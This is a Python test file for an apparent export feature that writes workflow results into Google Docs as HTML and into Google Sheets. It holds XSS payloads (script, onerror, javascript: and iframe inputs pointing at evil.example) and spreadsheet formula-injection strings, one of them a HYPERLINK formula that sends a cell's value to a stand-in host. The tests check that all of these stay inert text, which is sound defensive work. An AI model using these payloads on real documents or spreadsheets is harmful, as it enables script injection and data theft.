"""What Forge writes into Google for a workflow result (spec 022, T006, T007; plan P4; FR-7 to
FR-11, AC-2, AC-5, AC-6).

The Doc is HTML written by Forge alone: every text of the result is escaped, a link is its label
and its address, an image its alternative text, and nothing from the result is a tag. The Sheet is
one tab per table, its cells numbers or texts, never formulas.
"""

import html
import io
import json
import uuid
import zipfile
from html.parser import HTMLParser
from typing import Any

import pytest
from openpyxl import load_workbook

from app.calculation.workbook import MAX_TEXT
from app.schemas.answer_blocks import AnswerBlock, Chart, ChartCell, ChartColumn
from app.schemas.search import CitedSource, PassageAddress
from app.schemas.workflows import WorkflowFinal
from app.services.export_content import (
    INCOMPLETE,
    MAX_ROWS,
    MAX_TABS,
    ResultTooLarge,
    Sent,
    Source,
    counts_of,
    document_of,
    spreadsheet_of,
)
from app.services.spreadsheet_file import spreadsheet_file
from tests.fakes.drive import sheets_of

# Only these tags, written by Forge; `style` only on the codes, `charset` only on `meta`.
TAGS = {
    "html", "head", "meta", "body", "h1", "h2", "h3", "p", "strong", "em", "s", "ul", "ol", "li",
    "blockquote", "hr", "br", "table", "thead", "tbody", "tr", "th", "td", "pre", "code",
}  # fmt: skip


class Tags(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.found: list[tuple[str, list[tuple[str, str | None]]]] = []
        self.text = ""

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.found.append((tag, attrs))

    def handle_data(self, data: str) -> None:
        self.text += data


def read(document: str) -> Tags:
    """The tags of a Doc, all of them Forge's own, and its text as Google shows it."""
    tags = Tags()
    tags.feed(document)
    for tag, attrs in tags.found:
        assert tag in TAGS, tag
        names = {name for name, _ in attrs}
        assert names <= {"pre": {"style"}, "code": {"style"}, "meta": {"charset"}}.get(tag, set())
    return tags


def result(text: str, **fields: Any) -> WorkflowFinal:
    values: dict[str, Any] = {
        "text": text,
        "outcome": "answered",
        "citations": [],
        "readings": [],
        "limits": [],
        "incomplete": False,
        "truncated": False,
        "failed_step": None,
        "cost_usd": 0.01,
    }
    return WorkflowFinal.model_validate(values | fields)


def cited(n: int) -> CitedSource:
    address = PassageAddress(location_kind="none", page_start=None, page_end=None, heading_path=[])
    return CitedSource(
        n=n,
        chunk_id=uuid.uuid4(),
        document_id=uuid.uuid4(),
        document_name=f"nom-canari-{n}.pdf",
        knowledge_base_id=uuid.uuid4(),
        address=address,
        drive_path=None,
    )


def chart_of(line: int, values: list[str]) -> AnswerBlock:
    """A chart drawn from the table whose header is at `line`: its second column, as bars."""
    cells = [ChartCell(row=row, text=text, value=text) for row, text in enumerate(values)]
    column = ChartColumn(column=1, sources=[1], cells=cells)
    return AnswerBlock(
        id=f"table-{line}",
        state="ready",
        line=line,
        rows=len(values),
        columns=2,
        charts=[Chart(views=["bars"], columns=[column])],
    )


SHAPE = """# Bilan des loyers

Un **point** important et un *détail*, ~~barré~~.

## Détail

- premier
- second

1. un
2. deux

#### Titre profond

| Bail | Loyer |
|---|---:|
| Dupont | 1 200 |
| Martin | 950 |

```python
print("bonjour")
```

Une formule $a_1 * b_2 = c_3 * d$ et $$\\frac{1}{2}$$ en ligne, et `code_en_ligne`.

```mermaid
graph TD; A-->B
```

| Mois | Ventes |
|---|---|
| 2024 | 10 |
| 2025 | 12 |
"""


def test_document_shape() -> None:
    """AC-5 (FR-7, FR-11): titles, lists, a table, a code in a fixed-width font, a formula as
    written, a diagram as its source, a chart as the table of its data, « incomplete » first."""
    line_of_chart = SHAPE.splitlines().index("| Mois | Ventes |") + 1
    final = result(SHAPE, blocks=[chart_of(line_of_chart, ["10", "12"])])
    done = document_of(Sent.of(final), with_sources=True, sources=[])
    tags = read(done.html)
    written = [tag for tag, _ in tags.found]
    assert written.count("h1") == 1 and written.count("h2") == 1
    assert "<h3>Titre profond</h3>" in done.html  # no deeper than h3
    assert "<strong>point</strong>" in done.html and "<em>détail</em>" in done.html
    assert "<s>barré</s>" in done.html
    assert "<ul><li>premier</li><li>second</li></ul>" in done.html
    assert "<ol><li>un</li><li>deux</li></ol>" in done.html
    assert written.count("table") == 2  # the chart is the table of its data
    assert "<th>Bail</th><th>Loyer</th>" in done.html and "<td>1 200</td>" in done.html
    assert "<td>2025</td><td>12</td>" in done.html
    assert html.escape('print("bonjour")') in done.html
    assert html.escape("graph TD; A-->B") in done.html
    assert all(
        ("style", "font-family:'Courier New',monospace") in a for t, a in tags.found if t == "pre"
    )
    assert "<code style=" in done.html and "code_en_ligne" in done.html
    # Markdown takes nothing from a formula: neither its stars, nor its underscores, nor its
    # backslashes.
    assert "$a_1 * b_2 = c_3 * d$" in tags.text and "$$\\frac{1}{2}$$" in tags.text
    assert INCOMPLETE not in tags.text
    assert (done.counts.sections, done.counts.tables, done.counts.sources) == (3, 2, 0)

    incomplete = document_of(
        Sent.of(result(SHAPE, incomplete=True, limits=["cost"])), with_sources=True, sources=[]
    )
    body = incomplete.html.split("<body>", 1)[1]
    assert body.startswith(f"<p><strong>{INCOMPLETE}</strong></p>")


HOSTILE = """<script>alert(1)</script> <img src=x onerror=alert(1)> <a href="https://evil.example">x</a>

Voir [le site](https://evil.example/p?q=1&r=2) et <https://auto.example/a>,
[piège](javascript:alert(1)).

![logo de l'entreprise](https://evil.example/logo.png) &lt;b&gt;codé&lt;/b&gt;

<div onclick="x()">bloc</div>

| Nom | Note |
|---|---|
| <b>gras</b> | <iframe src="https://evil.example"></iframe> |
"""


def test_nothing_from_the_result_is_html() -> None:
    """AC-5 (FR-8, FR-10): tags, a script, an image and a link of the result are escaped text; a
    link is « label (address) », never active; an image is its alternative text."""
    done = document_of(Sent.of(result(HOSTILE)), with_sources=True, sources=[])
    tags = read(done.html)  # only Forge's tags, without any attribute from the result
    for written in ("<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<iframe"):
        assert written in tags.text
        assert html.escape(written, quote=False) in done.html
    assert "le site (https://evil.example/p?q=1&r=2)" in tags.text
    assert "https://auto.example/a," in tags.text  # an address alone is written once
    assert "auto.example/a (https" not in tags.text
    assert "[piège](javascript:alert(1))" in tags.text  # never a link
    assert "logo de l'entreprise" in tags.text and "logo.png" not in done.html
    assert "<b>codé</b>" in tags.text
    assert '<div onclick="x()">bloc</div>' in tags.text
    assert "<td>&lt;b&gt;gras&lt;/b&gt;</td>" in done.html
    assert "href" not in done.html.replace(html.escape('href="https://evil.example"'), "")


def test_sources_section() -> None:
    """AC-6 (FR-9): with the sources, their numbers and a « Sources » section with each title
    given by the caller, escaped; without, neither numbers nor section. A number in brackets that
    is no source, or in a code, stays."""
    text = "Préavis de trois mois [1], loyer [2] et dépôt [3]. Voir [9] et `prix[1]`."
    final = result(text, citations=[cited(1), cited(2), cited(3)])
    titles = [Source(1, "Bail <Dupont>.pdf"), Source(2, "Avenant.docx"), Source(3, "Etat.pdf")]

    kept = document_of(Sent.of(final), with_sources=True, sources=titles)
    tags = read(kept.html)
    assert "trois mois [1], loyer [2] et dépôt [3]." in tags.text
    assert "<h2>Sources</h2>" in kept.html
    for source in titles:
        assert f"[{source.n}] {source.title}" in tags.text
    assert "Bail &lt;Dupont&gt;.pdf" in kept.html
    assert kept.counts.sources == 3
    assert "nom-canari" not in kept.html  # the names the page sent are not used

    left = document_of(Sent.of(final), with_sources=False, sources=titles)
    tags = read(left.html)
    assert "Préavis de trois mois, loyer et dépôt. Voir [9] et prix[1]." in tags.text
    assert "Sources" not in tags.text
    assert all(source.title not in tags.text for source in titles)
    assert left.counts.sources == 3  # what the confirmation counted

    no_source = document_of(Sent.of(result("Rien.")), with_sources=True, sources=[])
    assert "Sources" not in no_source.html


# --- the Sheet (T007) ---


def values(sheet: dict[str, Any]) -> list[list[Any]]:
    """Each cell as Google receives it: its only value, or None when empty."""
    rows = sheet["data"][0]["rowData"]
    return [[_value(cell) for cell in row["values"]] for row in rows]


def _value(cell: dict[str, Any]) -> Any:
    given = cell.get("userEnteredValue")
    if given is None:
        return None
    ((kind, value),) = given.items()
    return {"numberValue": "n", "stringValue": "s"}.get(kind, kind), value


TWO_TABLES = """Introduction.

| Bail | Loyer (€) |
|---|---|
| Dupont | 1 200 |
| Martin | 950,5 |

Entre les deux.

| Mois | Ventes |
|---|---|
| Janvier | 10 |
| Février | 12 |
"""


def test_one_tab_per_table() -> None:
    """AC-2 (FR-7): one tab per table, in the order of the text, with its header, the table of a
    chart included; « incomplete » stays at the head of the file; without a table, none."""
    line = TWO_TABLES.splitlines().index("| Mois | Ventes |") + 1
    final = result(TWO_TABLES, blocks=[chart_of(line, ["10", "12"])])
    done = spreadsheet_of(Sent.of(final))
    assert [sheet["properties"]["title"] for sheet in done.sheets] == ["Tableau 1", "Tableau 2"]
    assert [sheet["properties"]["index"] for sheet in done.sheets] == [0, 1]
    first, second = (values(sheet) for sheet in done.sheets)
    assert first == [
        [("s", "Bail"), ("s", "Loyer (€)")],
        [("s", "Dupont"), ("n", 1200)],
        [("s", "Martin"), ("n", 950.5)],
    ]
    assert second == [
        [("s", "Mois"), ("s", "Ventes")],
        [("s", "Janvier"), ("n", 10)],
        [("s", "Février"), ("n", 12)],
    ]
    assert done.counts.tables == 2
    assert "note" not in json.dumps(done.sheets)

    incomplete = spreadsheet_of(Sent.of(result(TWO_TABLES, incomplete=True, limits=["volume"])))
    assert incomplete.sheets[0]["data"][0]["rowData"][0]["values"][0]["note"] == INCOMPLETE
    # Review m2 (FR-11): seen without hovering, in the first tab's title; the header stays in A1.
    assert [sheet["properties"]["title"] for sheet in incomplete.sheets] == [
        "Tableau 1 (incomplet)",
        "Tableau 2",
    ]
    assert values(incomplete.sheets[0]) == first

    nothing = Sent.of(result("Pas de tableau ici.\n\n- une liste"))
    assert counts_of(nothing).tables == 0
    assert spreadsheet_of(nothing).sheets == []


def test_numbers_stay_numbers() -> None:
    """AC-2 (FR-7): a column whose filled cells are all numbers, as the table of the screen reads
    them (spec 026), holds numbers; a unit, an ambiguous `1,234`, a leading zero, a mix: texts."""
    text = """| A | B | C | D | E | F |
|---|---|---|---|---|---|
| 1 200 | 12 € | 1,234 | 007 | 12 | -3,5 |
| 1.300,25 | 15 € | 2 | 8 | n/a | — |
| \u22124 | 3 € | 3 | 9 | 13 | 1 000 000 |
"""
    (sheet,) = spreadsheet_of(Sent.of(result(text))).sheets
    columns = list(zip(*values(sheet)[1:], strict=True))
    assert columns[0] == (("n", 1200), ("n", 1300.25), ("n", -4))
    assert columns[1] == (("s", "12 €"), ("s", "15 €"), ("s", "3 €"))
    assert columns[2] == (("s", "1,234"), ("s", "2"), ("s", "3"))
    assert columns[3] == (("s", "007"), ("s", "8"), ("s", "9"))
    assert columns[4] == (("s", "12"), ("s", "n/a"), ("s", "13"))
    assert columns[5] == (("n", -3.5), ("s", "—"), ("n", 1_000_000))


@pytest.mark.parametrize(
    "cell",
    ['=HYPERLINK("https://evil.example/?x="&A1;"clic")', "+1+1", "-2+3", "@SUM(A1:A2)", "=1+1"],
)
def test_no_formula_ever(cell: str) -> None:
    """AC-5 (FR-10, Q4): a cell that starts with `=`, `+`, `-` or `@` is a text, never a formula,
    and no `formulaValue` is ever written."""
    text = f"| Nom | Valeur |\n|---|---|\n| piège | {cell} |\n| autre | {cell} |\n"
    (sheet,) = spreadsheet_of(Sent.of(result(text))).sheets
    assert values(sheet)[1:] == [[("s", "piège"), ("s", cell)], [("s", "autre"), ("s", cell)]]
    assert "formulaValue" not in json.dumps(sheet)


def test_too_large() -> None:
    """Plan P4: beyond 50 tabs, 5,000 rows a tab or 2 MB of HTML, nothing is written."""
    table = "| A | B |\n|---|---|\n| x | 1 |\n\n"
    spreadsheet_of(Sent.of(result(table * MAX_TABS)))
    with pytest.raises(ResultTooLarge):
        spreadsheet_of(Sent.of(result(table * (MAX_TABS + 1))))

    rows = "| A | B |\n|---|---|\n" + "| x | 1 |\n" * (MAX_ROWS - 1)
    spreadsheet_of(Sent.of(result(rows)))  # the header is a row
    with pytest.raises(ResultTooLarge):
        spreadsheet_of(Sent.of(result(rows + "| y | 2 |\n")))

    with pytest.raises(ResultTooLarge):  # escaped, it is larger than written
        document_of(Sent.of(result("<" * 600_000)), with_sources=True, sources=[])
    document_of(Sent.of(result("a" * 600_000)), with_sources=True, sources=[])


# --- the file sent for a Sheet (ADR-0045) ---------------------------------------------------------


def test_the_file_holds_the_same_tabs() -> None:
    """AC-2, AC-5 (FR-7, FR-10, FR-11): the tabs, their header, the numbers and the note; a text
    that looks like a formula stays one, and says it twice."""
    hostile = '=HYPERLINK("https://evil.example/?x="&A1;"clic")'
    text = f"{TWO_TABLES}\n\n| Nom | Valeur |\n|---|---|\n| {hostile} | -2+3 |\n"
    sheets = spreadsheet_of(Sent.of(result(text, incomplete=True, limits=["volume"]))).sheets
    data = spreadsheet_file(sheets)

    found = sheets_of(data)
    assert [s["properties"]["title"] for s in found] == [s["properties"]["title"] for s in sheets]
    assert [values(sheet) for sheet in found] == [values(sheet) for sheet in sheets]
    assert found[0]["data"][0]["rowData"][0]["values"][0]["note"] == INCOMPLETE
    book = load_workbook(io.BytesIO(data))
    assert [page.freeze_panes for page in book.worksheets] == ["A2"] * len(sheets)
    for cell in book.worksheets[-1][2]:
        assert (cell.data_type, bool(cell.quotePrefix)) == ("s", True)
    with zipfile.ZipFile(io.BytesIO(data)) as package:
        pages = [n for n in package.namelist() if n.startswith("xl/worksheets/sheet")]
        read = b"".join(package.read(name) for name in pages)
    assert pages and b"<f>" not in read and b"<hyperlink" not in read


def test_a_cell_is_never_cut_nor_breaks_the_file() -> None:
    def written(text: str) -> bytes:
        return spreadsheet_file(
            spreadsheet_of(Sent(f"| A |\n|---|\n| {text} |", frozenset(), False)).sheets
        )

    (sheet,) = sheets_of(written("un\x0bdeux"))
    assert values(sheet)[1] == [("s", "un deux")]
    written("a" * MAX_TEXT)
    with pytest.raises(ResultTooLarge):
        written("a" * (MAX_TEXT + 1))
